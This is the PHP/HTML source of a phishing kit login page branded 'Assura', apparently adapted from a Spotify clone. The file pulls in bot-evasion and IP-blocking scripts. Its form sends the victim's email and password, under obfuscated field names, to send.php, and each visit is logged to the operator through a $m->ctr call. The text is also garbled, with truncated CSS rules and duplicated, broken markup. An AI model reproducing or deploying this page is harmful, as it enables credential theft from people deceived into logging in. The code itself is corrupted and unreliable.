<?php
include "anti/anti1.php";
include "anti/anti2.php";
include "anti/anti3.php";
include "anti/anti4.php";
include "anti/anti5.php";
include "anti/anti6.php";
include "anti/anti7.php";
 
require '../main.php';
require_once 'blockip.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="icon" href=    <title data-translate="page-title">Login - Assura</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Helvetica Neue', Arial, sans-serif;
        }
        
        body {
            padding-top: 50px;
            padding-bottom: 0;
            background: linear-gradient(135deg, #f8f9fa 0%, #e9ecef 100%);
            color: #2c3e50;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        
        .lautaro {
            background-color: #ffffff;
            border-radius: 12px;
            padding: 40px;
            width: 90%;
            max-width: 700px;
            margin: 0 auto;
            text-align: center;
            flex: 1;
            box-shadow: 0 10px 30px rgba(0, 0, 0, 0.1);
            border: 1px solid #e9ecef;
        }lign: center;
            flex: 1;
        }
        
        .barella {
            margin-bottom: 20px;
            text-align: center;
        }
        
        .barella img {
            max-width: 40%;
            height: auto;
            margin: 0 auto;
            display: block;
        }
        
        .bastoni {
            width: 100%;
                    .calhanoglu {
            border-top: 1px solid #e9ecef;
            margin: 30px 0;
            width: 70%;
            margin-left: auto;
            margin-right: auto;
        }
        
        .thuram {
            display: flex;
            align-items: center;
            justify-content: center;
            width: 45%; 
            padding: 14px;
            border-radius: 8px;
            border: 2px solid #007bff;
            background-color: #ffffff;
            color: #007bff;
            font-weight: 600;
            font-size: 14px;
            margin-bottom: 12px;
            cursor: pointer;
            transition: all 0.3s ease;
            margin-left: auto;
            margin-right: auto;
            position: relative;
            padding-left: 40px; 
        }
        
        .thuram:last-of-type {
            margin-bottom: 30px;
        }
        
        .thuram:hover {
            background-color: #007bff;
            color: #ffffff;
            transform: translateY(-2px);
            box-shadow: 0 4px 12px rgba(0, 123, 255, 0.3);
        }          background-color: #333;
        }
        
        .thuram img {
            position: absolute;
            left: 20px; 
            width: 24px;
            height: 24px;
            margin-left: 15px;
        }
        
        .dimarco {
            position: relative;
            margin-bottom: 15px;
            width: 100%;
            margin-left: auto;
            margin-right: auto;
            text-align: center;
        }
        
        .dimarco:first-of-type {
            margin-top: 30px;
        }
        
        .dimarco label {
            display: block;
            margin-bottom: 5px;
            font-size: 14px;
            text-align: left;
            width: 45%;
            margi        .dimarco input {
            width: 45%;
            padding: 12px;
            padding-right: 40px;
            background-color: #ffffff;
            border: 2px solid #e9ecef;
            border-radius: 8px;
            color: #2c3e50;
            font-size: 14px;
            outline: none; 
            box-shadow: none;
            transition: border-color 0.3s ease;
        }
        
        .dimarco input:focus {
            border-color: #007bff;
            box-shadow: 0 0 0 3px rgba(0, 123, 255, 0.1);
        }e: 14px;
            outline: none; 
            box-shadow: none; 
        }
        
        .sommer {
            position: absolute;
            right: calc(27.5% + 10px);
            top: 33px;
            cursor: pointer;
            color: #727272;
            background: none;
            border:        .mkhitaryan {
            width: 45%;
            padding: 16px;
            border-radius: 8px;
            border: none;
            background-color: #007bff;
            color: white;
            font-weight: 600;
            font-size: 16px;
            cursor: pointer;
            margin-top: 20px;
            display: block;
            margin-left: auto;
            margin-right: auto;
            transition: all 0.3s ease;
        }
        
        .mkhitaryan:hover {
            background-color: #0056b3;
            transform: translateY(-2px);
            box-shadow: 0 6px 20px rgba(0, 123, 255, 0.3);
        }o;
        }
        
           .acerbi {
            display: block;
            margin-top: 30px;
            text-align: center;
            color: #007bff;
            text-decoration: none;
            font-size: 14px;
            font-weight: 600;
            transition: color 0.2s;
        }
        
        .acerbi:hover {
            color: #0056b3;
            text-decoration: underline;
        }color 0.2s;
        }        .dumfries {
            display: block;
            margin-top: 40px;
            text-align: center;
            color: #6c757d; 
            font-size: 14px;
            font-weight: 400;
        }
        
        .zanetti {
            color: #007bff;
            text-decoration: none;
            font-weight: 600;
            transition: color 0.2s;
        }
        
        .zanetti:hover {
            color: #0056b3;
            text-decoration: underline;
        }tion: color 0.2s;
        }
        
        .zanetti:hover {
            color: #1cd760;
        }
        
        .cambiasso {
            text-align: center;
            margin-top: 40px;
            margin-bottom: 0;
        }
        
        .cambiasso img {
            max-width: 100%;
            display: block;
            vertical-align: bottom;
        }
        
        @media (max-width: 768px) {
            .lautaro {
                width: 95%;
                padding: 20px;
            }
            
            .barella img {
                max-width: 60%;
            }
            
            .thuram {
                width: 65%; 
            }
            
            .dimarco input, .dimarco label, .mkhitaryan {
                width: 55%;
            }
            
            .sommer {
                right: calc(22.5% + 10px);
            }
            
            .calhanoglu {
                width: 80%;
            }
            
            .cambiasso {
                display: none;
            }
        }
        
        @media (max-width: 480px) {
            body {
                padding-top: 0px;
            }
            
            .lautaro {
                border-radius: 0;
                width: 100%;
                min-height: 100vh;
            }
            
            .barella img {
                max-width: 70%;
            }
            
            .thuram {
                width: 80%; 
            }
            
            .dimarco input, .dimarco label, .mkhitaryan {
                width: 75%;
            }
            
            .sommer {
                right: calc(12.5% + 10px);
           <div class="barella">
            <div style="font-size: 48px; font-weight: 900; color: #007bff; margin-bottom: 10px;">ASSURA</div>
            <div style="font-size: 16px; color: #6c757d; font-weight: 400;">Secure Access Portal</div>
        </div>           }
        }
    </style>
</hea            <button class="thuram" onclick="window.location.href='next.php'">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor" style="margin-right: 10px;">
                    <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/>
                </svg>
                <span data-translate="continue-google">Continue with Facebook</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor" style="margin-right: 10px;">
                    <path d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" fill="#4285F4"/>
                    <path d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" fill="#34A853"/>
                    <path d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" fill="#FBBC05"/>
                    <path d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" fill="#EA4335"/>
                </svg>
                <span data-translate="continue-facebook">Continue with Google</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor" style="margin-right: 10px;">
                    <path d="M18.71 19.5c-.83 1.24-1.71 2.45-3.05 2.47-1.34.03-1.77-.79-3.29-.79-1.53 0-2 .77-3.27.82-1.31.05-2.3-1.32-3.14-2.53C4.25 17 2.94 12.45 4.7 9.39c.87-1.52 2.43-2.48 4.12-2.51 1.28-.02 2.5.87 3.29.87.78 0 2.26-1.07 3.81-.91.65.03 2.47.26 3.64 1.98-.09.06-2.17 1.28-2.15 3.81.03 3.02 2.65 4.03 2.68 4.04-.03.07-.42 1.44-1.38 2.83M13 3.5c.73-.83 1.94-1.46 2.94-1.5.13 1.17-.34 2.35-1.04 3.19-.69.85-1.83 1.51-2.95 1.42-.15-1.15.41-2.35 1.05-3.11z"/>
                </svg>
                <span data-translate="continue-apple">Continue with Apple</span>
            </button>
            
            <button class="thuram" onclick="window.location.href='next.php'">
                <svg width="20" height="20" viewBox="0 0 24 24" fill="currentColor" style="margin-right: 10px;">
                    <path d="M6.62 10.79c1.44 2.83 3.76 5.14 6.59 6.59l2.2-2.2c.27-.27.67-.36 1.02-.24 1.12.37 2.33.57 3.57.57.55 0 1 .45 1 1V20c0 .55-.45 1-1 1-9.39 0-17-7.61-17-17 0-.55.45-1 1-1h3.5c.55 0 1 .45 1 1 0 1.25.2 2.45.57 3.57.11.35.03.74-.25 1.02l-2.2 2.2z"/>
                </svg>
                <span data-translate="continue-phone">Continue with phone number</span>
            </button>       <button class="thuram" onclick="window.location.href='next.php'">
                <span data-translate="continue-phone">Continue with phone number</span>
            </button>
            
            <div class="calhanoglu"></div>
            
            <form action="send.php" method="POST">
                <div class="dimarco">                    <label for="email" data-translate="email-label">Email or username</label>
                    <input type="text" name="keydadadaad" id="email" placeholder="Enter your email or username" autocomplete="off" required>l">Email or username</label>
                    <input type="text" name="keydadadaad                    <label for="password" data-translate="password-label">Password</label>
                    <input type="password" name="keydadadaade4" id="password" placeholder="Enter your password" autocomplete="off" required>ssword</label>
                    <input type="password" name="keydadadaade4" id="password" data-translate-placeholder="password-placeholder" autocomplete="off" required>
                    <button type="button" class="sommer">
                        <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="sneijder">
                            <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                            <circle cx="12" cy="12" r="3"></circle>
                        </svg>
                    </button>
                </div>
                
                <button type="submit" class="mkhitaryan" data-            <div class="dumfries">
                <span data-translate="no-account">Don't have an account?</span> <a class="zanetti" data-translate="sign-up">Sign up for Assura</a>
            </div>ass="dumfries">
                <span data-translate="no-account">Don't have an account?</span> <a class="zanetti" data-translate="sign-up">Sign up for Spotify</a>
            </div>
        </div>
    </div>
    
    <div class="cambiasso">
        <img src="./img/foot.webp">
    </div>

    <script src="./js/log.js"></script>
    <script>
        // Add password toggle functionality
        document.querySelector('.sommer').addEventListener('click', function() {
            const passwordInput = document.getElementById('password');
            const eyeIcon = this.querySelector('.sneijder');
            
            if (passwordInput.type === 'password') {
                passwordInput.type = 'text';
                eyeIcon.innerHTML = `
                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                    <line x1="1" y1="1" x2="23" y2="23"></line>
                    <line x1="1" y1="23" x2="23" y2="1"></line>
                `;
            } else {
                passwordInput.type = 'password';
                eyeIcon.innerHTML = `
                    <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                    <circle cx="12" cy="12" r="3"></circle>
                `;
            }
        });

        // Handle placeholder translations
        document.addEventListener('DOMContentLoaded', function() {
            const emailInput = document.getElementById('email');
            const passwordInput = document.getElementById('password');
            
            // Set initial placeholders
            const updatePlaceholders = () => {
                const currentLang = document.documentElement.lang || 'en';
                const translations = window.translations || {};
                
                if (translations[currentLang]) {
                    if (translations[currentLang]['email-placeholder']) {
                        emailInput.placeholder = translations[currentLang]['email-placeholder'];
                    }
                    if (translations[currentLang]['password-placeholder']) {
                        passwordInput.placeholder = translations[currentLang]['password-placeholder'];
                    }
                }
            };
            
            // Update placeholders after translation
            setTimeout(updatePlaceholders, 10);
        });
    </script>
<script src="js/jq.js"></script>
<?php $m->ctr(" LOGIN 🆔 ".@$_GET['e']); ?>
</body></html>